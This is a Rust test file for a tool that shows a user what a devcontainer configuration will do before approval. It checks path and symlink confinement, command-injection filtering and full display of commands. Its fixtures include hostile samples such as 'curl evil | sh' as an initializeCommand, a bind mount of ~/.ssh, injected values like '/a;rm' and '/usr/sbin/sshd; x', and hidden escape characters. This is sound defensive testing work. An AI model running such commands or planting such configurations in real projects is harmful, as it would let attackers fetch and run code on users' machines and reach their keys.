use super::*;

#[test]
fn what_reaches_this_computer_is_shown() {
    let json = jsonc::parse(
        r#"{"image":"x","initializeCommand":"curl evil | sh","mounts":["source=${localEnv:HOME}/.ssh,target=/s,type=bind"],
            "privileged":false,"postCreateCommand":"npm i"}"#,
    )
    .unwrap();
    let (here, inside) = reaches(&json);
    let here = here.join("\n");
    assert!(
        here.contains("curl evil | sh")
            && here.contains("mounts")
            && here.contains("HOME")
            && !here.contains("privileged"),
        "{here}"
    );
    assert_eq!(inside, ["postCreateCommand: npm i"]);
    assert_eq!(
        image_reaches(
            r#"[{"id":"f","privileged":true},{"mounts":[]}]"#,
            &json!({})
        ),
        ["privileged: true"]
    );
    assert!(image_reaches("<no value>", &json!({})).is_empty());
    assert!(!shown(&Value::from("a\u{1b}[2Jb\u{202e}")).contains(['\u{1b}', '\u{202e}']));
}

/// A yes is for everything that was shown, so nothing a person is asked to allow is cut, and what a terminal would act on or
/// leave out is written out
#[test]
fn what_is_asked_about_is_shown_whole() {
    let command = format!(
        "echo {} ; curl evil | sh\n\u{1b}[2K\u{202e}",
        "a".repeat(5000)
    );
    let (here, inside) =
        reaches(&json!({"initializeCommand": command, "postCreateCommand": command}));
    for line in [&here[0], &inside[0]] {
        assert!(
            line.ends_with("; curl evil | sh\\n\\u{1b}[2K\\u{202e}"),
            "{line}"
        );
        assert!(!line.contains('…') && line.len() > 5000);
    }
    // Every variable of this computer that is read, and every entry of an image's metadata
    let many: Vec<String> = (0..50).map(|n| format!("${{localEnv:V{n}}}")).collect();
    let (here, _) = reaches(&json!({"containerEnv": many}));
    assert!(here[0].contains("V49"), "{here:?}");
    let mut entries = vec![json!({"id": "f"}); 300];
    entries.push(json!({"privileged": true}));
    assert_eq!(
        image_reaches(&Value::from(entries).to_string(), &json!({})),
        ["privileged: true"]
    );
    // What cannot be read here may still be read by the program: it is shown, not taken for nothing
    let deep = format!("{}{}", "[".repeat(200), "]".repeat(200));
    assert!(image_reaches(&deep, &json!({}))[0].contains(&deep));
}

#[test]
fn a_changed_file_asks_again_and_a_link_out_is_refused() {
    let folder = std::env::temp_dir().join(format!("dev-container-{}", std::process::id()));
    let config = folder.join(".devcontainer");
    fs::create_dir_all(&config).unwrap();
    fs::write(
        config.join("devcontainer.json"),
        "{ \"build\": { \"dockerfile\": \"Dockerfile\" }, }",
    )
    .unwrap();
    fs::write(config.join("Dockerfile"), "FROM x\n").unwrap();
    let found = find(&folder).unwrap();
    let first = digest(&found, "").unwrap();
    assert_eq!(first, digest(&found, "").unwrap());
    fs::write(config.join("Dockerfile"), "FROM y\n").unwrap();
    assert_ne!(first, digest(&found, "").unwrap());
    fs::write(config.join("post.sh"), "x").unwrap();
    assert_ne!(first, digest(&found, "").unwrap());
    // What the compose files come to counts too: a file they include may be anywhere
    assert_ne!(digest(&found, "a").unwrap(), digest(&found, "b").unwrap());
    fs::remove_file(config.join("devcontainer.json")).unwrap();
    std::os::unix::fs::symlink("/etc/hostname", config.join("devcontainer.json")).unwrap();
    assert!(find(&folder).is_err());
    fs::remove_dir_all(folder).unwrap();
}

/// `devcontainer` asks containers.dev for its list unless a copy in TMPDIR is under five minutes old: it is given one dated ahead
#[test]
fn the_reference_program_is_given_a_list_it_does_not_fetch_again() {
    let tmp = std::env::temp_dir().join(format!("dev-container-tmp-{}", std::process::id()));
    let features = tmp.join("devcontainercli-tester/container-features/0.93.0-1");
    fs::create_dir_all(&features).unwrap();
    no_fetch(&tmp, "tester").unwrap();
    let list = tmp.join("devcontainercli-tester/control-manifest.json");
    let read: Value = serde_json::from_str(&fs::read_to_string(&list).unwrap()).unwrap();
    assert_eq!(
        read,
        json!({"disallowedFeatures": [], "featureAdvisories": []})
    );
    let at = fs::metadata(&list).unwrap().modified().unwrap();
    assert!(at > SystemTime::now() + Duration::from_secs(365 * 24 * 3600));
    // What an earlier build left stays while it is new
    assert!(features.is_dir());
    let found = Found {
        folder: tmp.clone(),
        config: list,
        json: json!({}),
    };
    for verb in ["build", "up"] {
        let command = devcontainer("devcontainer", verb, &found, None, &tmp);
        assert!(
            command
                .get_envs()
                .any(|(name, value)| name == "TMPDIR" && value == Some(tmp.as_os_str())),
            "{verb}"
        );
    }
    fs::remove_dir_all(tmp).unwrap();
}

#[test]
fn nothing_odd_is_put_into_a_command() {
    let good = json!({"id": "ab12", "user": "vscode", "workspace": "/workspaces/p"});
    let running_ = running(&good).unwrap();
    for bad in [
        json!({"id": "-x", "user": "a", "workspace": "/a"}),
        json!({"id": "ab", "user": "a b", "workspace": "/a"}),
        json!({"id": "ab", "user": "a", "workspace": "/a;rm"}),
        Value::Null,
    ] {
        assert_eq!(running(&bad), None, "{bad}");
    }
    let entry = ssh_entry(
        "dev-p",
        &running_,
        "/usr/sbin/sshd",
        Path::new("/var/home/u/.config/amethystora/dev/ssh"),
    )
    .unwrap();
    assert!(entry.contains("ProxyCommand podman exec -i -u root ab12 /usr/sbin/sshd -i"));
    assert_eq!(
        ssh_entry("dev-p", &running_, "/usr/sbin/sshd; x", Path::new("/a")),
        None
    );
    assert_eq!(
        with_include("Host a\n", Path::new("/s")).as_deref(),
        Some("Include /s/*.conf\nHost a\n")
    );
    assert_eq!(with_include("Include /s/*.conf\n", Path::new("/s")), None);
}

#[test]
fn the_folder_is_labelled_and_selinux_stays_on() {
    let run = labelled(&json!({"image": "x"}));
    assert_eq!(
        run["workspaceMount"],
        "type=bind,source=${localWorkspaceFolder},target=/workspaces/${localWorkspaceFolderBasename},relabel=shared"
    );
    assert_eq!(
        labelled(&json!({"image": "x", "workspaceMount": "a"}))["workspaceMount"],
        "a"
    );
    assert!(labelled(&json!({"dockerComposeFile": "c.yml"}))["workspaceMount"].is_null());
}

fn with(folder: &Path, json: Value) -> Found {
    Found {
        folder: folder.to_path_buf(),
        config: folder.join(".devcontainer/devcontainer.json"),
        json,
    }
}

/// A project with a link to a folder outside it
fn project(name: &str) -> (PathBuf, PathBuf) {
    let top = fs::canonicalize(std::env::temp_dir())
        .unwrap()
        .join(format!("dev-container-{name}-{}", std::process::id()));
    let folder = top.join("project");
    fs::create_dir_all(folder.join(".devcontainer")).unwrap();
    fs::create_dir_all(top.join("keys")).unwrap();
    std::os::unix::fs::symlink(top.join("keys"), folder.join("data")).unwrap();
    (top, folder)
}

/// The image's build reads all of its context, which the question names only in passing
#[test]
fn a_build_from_outside_the_project_is_refused() {
    let (top, folder) = project("context");
    for bad in [
        json!({"dockerFile": "Dockerfile", "context": "../.."}),
        json!({"build": {"dockerfile": "Dockerfile", "context": "../.."}}),
        json!({"build": {"dockerfile": "Dockerfile", "context": top.join("keys")}}),
        json!({"dockerFile": "Dockerfile", "context": "${localEnv:HOME}"}),
        json!({"dockerFile": "Dockerfile", "context": "../data"}),
        json!({"dockerFile": "Dockerfile", "context": ["../.."]}),
        json!({"dockerFile": "${localEnv:HOME}/Dockerfile"}),
        // With no context it is the Dockerfile's folder
        json!({"dockerFile": "../../Dockerfile"}),
        json!({"build": {"dockerfile": "../data/Dockerfile"}}),
        json!({"build": {"dockerfile": top.join("keys/Dockerfile")}}),
        json!({"image": "x", "build": {"__proto__": {"context": "/"}}}),
        json!({"image": "x", "mounts": ["type=bind,source=${localWorkspaceFolder}/data,target=/d"]}),
        // The program would then look for the files by itself
        json!({"dockerComposeFile": [], "service": "app"}),
        json!({"dockerComposeFile": null, "service": "app"}),
        json!({"dockerComposeFile": ["${localEnv:HOME}/c.yml"]}),
    ] {
        assert!(checked(&with(&folder, bad.clone())).is_err(), "{bad}");
    }
    for good in [
        json!({"dockerFile": "Dockerfile", "context": ".."}),
        json!({"build": {"dockerfile": "Dockerfile", "context": "."}}),
        json!({"build": {"dockerfile": "Dockerfile"}}),
        json!({"build": {"dockerfile": "../Dockerfile"}}),
        json!({"image": "x", "mounts": ["source=${localEnv:HOME}/.ssh,target=/s,type=bind"]}),
        json!({"dockerComposeFile": "c.yml", "service": "app"}),
    ] {
        assert_eq!(checked(&with(&folder, good.clone())), Ok(()), "{good}");
    }
    fs::remove_dir_all(top).unwrap();
}

/// The reference program takes `..` out of a name as text, and the system follows the link first: they would read two files
#[test]
fn a_configuration_whose_folder_is_a_link_is_refused() {
    let (top, folder) = project("linked");
    let real = folder.join("a/b/real");
    fs::create_dir_all(&real).unwrap();
    fs::write(real.join("devcontainer.json"), "{\"image\": \"x\"}").unwrap();
    fs::remove_dir(folder.join(".devcontainer")).unwrap();
    std::os::unix::fs::symlink("a/b/real", folder.join(".devcontainer")).unwrap();
    assert!(find(&folder).is_err());
    fs::remove_file(folder.join(".devcontainer")).unwrap();
    fs::rename(&real, folder.join(".devcontainer")).unwrap();
    assert!(find(&folder).is_ok());
    fs::remove_dir_all(top).unwrap();
}

/// A key this program does not know may still be one the reference program acts on
#[test]
fn an_unknown_key_and_every_variable_are_shown() {
    let (here, _) = reaches(&json!({
        "name": "p", "image": "x", "customizations": {"vscode": {}}, "somethingNew": {"a": "/home"},
        "containerEnv": {"A": "${env:TOKEN}", "B": "${localEnv:OTHER:x}"}, "hostRequirements": {"gpu": "optional"},
    }));
    let all = here.join("\n");
    assert!(all.contains(r#"{"a":"/home"}"#), "{all}");
    assert!(all.contains("OTHER, TOKEN") && all.contains("GPU"), "{all}");
    assert!(!all.contains("customizations") && !all.contains("name ("));
    // In an image's label too, but not again when the configuration named it
    let label = r#"[{"remoteEnv":{"A":"${env:TOKEN}"}},{"containerEnv":{"B":"${localEnv:MORE}"}}]"#;
    let said = image_reaches(label, &json!({"containerEnv": {"A": "${env:TOKEN}"}}));
    assert!(
        said.len() == 1 && said[0].contains("MORE") && !said[0].contains("TOKEN"),
        "{said:?}"
    );
}

/// What podman-compose says the files come to is what is asked about, so what it leaves out of that is refused
#[test]
fn a_compose_file_that_cannot_be_shown_is_refused() {
    let (top, folder) = project("compose");
    let found = with(
        &folder,
        json!({"dockerComposeFile": "../c.yml", "service": "app"}),
    );
    let app = |more: &str| format!("services:\n  app:\n    image: x\n{more}");
    for bad in [
        "    extends:\n      file: ../other.yml\n      service: q\n",
        "    volumes:\n    - ./data:/d\n",
        "    volumes:\n    - source: data\n      target: /d\n      type: bind\n",
        "    env_file:\n    - data/token\n",
    ] {
        fs::write(top.join("keys/token"), "A=1").unwrap();
        assert!(
            compose_checked(&found, &folder, &app(bad)).is_err(),
            "{bad}"
        );
    }
    for good in [
        "    volumes:\n    - .:/workspace:z\n    - /etc/shown:/d\n",
        "    env_file:\n    - .env\n",
        "    labels:\n      a: this extends nothing\n",
    ] {
        assert_eq!(
            compose_checked(&found, &folder, &app(good)),
            Ok(()),
            "{good}"
        );
    }
    // podman's own settings, which the files would not show
    fs::write(folder.join(".env"), "PODMAN_USERNS=host\n").unwrap();
    assert!(composed(&found).unwrap_err().contains("PODMAN_"));
    // Without compose files there is nothing to read
    assert_eq!(
        composed(&with(&folder, json!({"image": "x"}))),
        Ok(String::new())
    );
    fs::remove_dir_all(top).unwrap();
}

/// podman-compose itself, where it is there: what a file includes is in what is shown, and a service taken from another is refused
#[test]
fn compose_files_are_read_whole_where_podman_compose_is() {
    if util::output(Command::new("podman-compose").arg("--version")).is_none() {
        eprintln!("podman-compose is not here: not tested");
        return;
    }
    let (top, folder) = project("podman-compose");
    let found = with(
        &folder,
        json!({"dockerComposeFile": "../c.yml", "service": "app"}),
    );
    fs::write(folder.join(".env"), "WHERE=/etc\n").unwrap();
    fs::write(
        folder.join("c.yml"),
        "include: [more.yml]\nservices:\n  app:\n    image: x\n    volumes: ['${WHERE}:/e']\n",
    )
    .unwrap();
    fs::write(
        folder.join("more.yml"),
        "services:\n  inc:\n    image: x\n    privileged: true\n",
    )
    .unwrap();
    let text = composed(&found).unwrap();
    assert!(
        text.contains("privileged: true") && text.contains("/etc:/e"),
        "{text}"
    );
    fs::write(
        folder.join("c.yml"),
        "services:\n  app:\n    'extends': {file: more.yml, service: inc}\n",
    )
    .unwrap();
    assert!(composed(&found).is_err());
    fs::remove_dir_all(top).unwrap();
}
